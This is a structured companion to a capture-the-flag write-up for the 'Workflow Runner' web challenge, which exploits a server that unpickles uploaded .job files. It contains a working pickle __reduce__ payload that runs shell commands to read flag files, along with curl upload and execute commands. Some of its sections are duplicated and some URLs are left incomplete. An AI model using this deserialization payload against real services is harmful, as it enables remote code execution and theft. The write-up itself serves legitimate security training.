# Workflow Runner

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD59A37B996F58C5`
> Repository: AnouarVision/ctf-writeups
> Original path: ITSCyberGame/InPresenza_2026_Padova/QuartiDiFinale/Web/WorkflowRunner/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/InPresenza_2026_Padova/QuartiDiFinale/Web/WorkflowRunner/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

"Here jobs can run without problems, as long as they conform to the format I want. Any objections? Let's see what you can do." An internal panel allows uploading and executing company "workflow" files with extension .job. A sample file can be downloaded and users can upload their own. The description explicitly mentions a "Python serializer".

## Concept

The sample is a binary file. Inspect magic bytes: Prefix \x80\x04 indicates Python pickle protocol 4 — the file is produced with pickle.dumps(). The server calls pickle.loads() on uploaded files without validation. pickle executes object reduction hooks (e.g. reduce) during deserialization, enabling arbitrary code execution.

## Objective

Reproduce the documented solution for Workflow Runner and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Recon
- 1. Recon (command 2)
- 2. `.job` format analysis — insecure deserialization
- 2. `.job` format analysis — insecure deserialization (command 2)

## Tools

curl, python, file

## Phases

### recon: 1. Recon

Check the homepage: Endpoints discovered: GET /sample — download example workflow POST /upload — upload a .job file GET /run/{id} — execute a stored job Download the sample:

```bash
curl -s http://sfide.itscybergame.it:/
```

### recon: 1. Recon (command 2)

Check the homepage: Endpoints discovered: GET /sample — download example workflow POST /upload — upload a .job file GET /run/{id} — execute a stored job Download the sample:

```bash
curl -s http://sfide.itscybergame.it:/sample -o sample.job
file sample.job
# sample.job: data
```

### analysis: 2. `.job` format analysis — insecure deserialization

The sample is a binary file. Inspect magic bytes: Prefix \x80\x04 indicates Python pickle protocol 4 — the file is produced with pickle.dumps(). The server calls pickle.loads() on uploaded files without validation. pickle executes object reduction hooks (e.g. reduce) during deserialization, enabling arbitrary code execution.

```python
data = open('sample.job','rb').read()
print(repr(data[:10]))
# b'\x80\x04\x95\x8f\x00\x00\x00\x00\x00\x00\x00'
```

### analysis: 2. `.job` format analysis — insecure deserialization (command 2)

The sample is a binary file. Inspect magic bytes: Prefix \x80\x04 indicates Python pickle protocol 4 — the file is produced with pickle.dumps(). The server calls pickle.loads() on uploaded files without validation. pickle executes object reduction hooks (e.g. reduce) during deserialization, enabling arbitrary code execution.

```python
import pickle
obj = pickle.loads(data)
print(obj)
# {'workflow': 'demo-report', 'version': 1, 'steps': [...], 'owner': 'team-automazioni', 'status': 'ok'}
```

### exploitation: 3. Upload/run flow

POST /upload saves the file and redirects to /. The homepage lists uploaded jobs with an "Execute" link: GET /run/{id}. /run/{id} performs pickle.loads() and displays the returned value on the page. Example link shown on the page:

Documented artifact:
Execute

**Expected:** returned value on the page.

### exploitation: 4. Exploit — Pickle RCE

Build a payload exploiting reduce to run a shell command and return its stdout as the job result: Upload the exploit: Find the job ID and execute it: Server response example:

```python
import pickle, subprocess

class Exploit(object):
    def __reduce__(self):
        cmd = "cat /flag* /home/*/flag* /root/flag* /app/flag* 2>/dev/null"
        return (subprocess.check_output, (['/bin/sh','-c', cmd],))

payload = pickle.dumps(Exploit())
open('exploit.job','wb').write(payload)
```

### exploitation: 4. Exploit — Pickle RCE (command 2)

Build a payload exploiting reduce to run a shell command and return its stdout as the job result: Upload the exploit: Find the job ID and execute it: Server response example:

```bash
curl -s -X POST http://sfide.itscybergame.it:/upload \
  -F "job_file=@exploit.job;filename=exploit.job"
# → redirect to /
```

### exploitation: 4. Exploit — Pickle RCE (command 3)

Build a payload exploiting reduce to run a shell command and return its stdout as the job result: Upload the exploit: Find the job ID and execute it: Server response example:

```bash
curl -s http://sfide.itscybergame.it:/ | grep "Execute"
curl -s http://sfide.itscybergame.it:/run/
```

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `ITSCyberGame/InPresenza_2026_Padova/QuartiDiFinale/Web/WorkflowRunner/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/InPresenza_2026_Padova/QuartiDiFinale/Web/WorkflowRunner/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
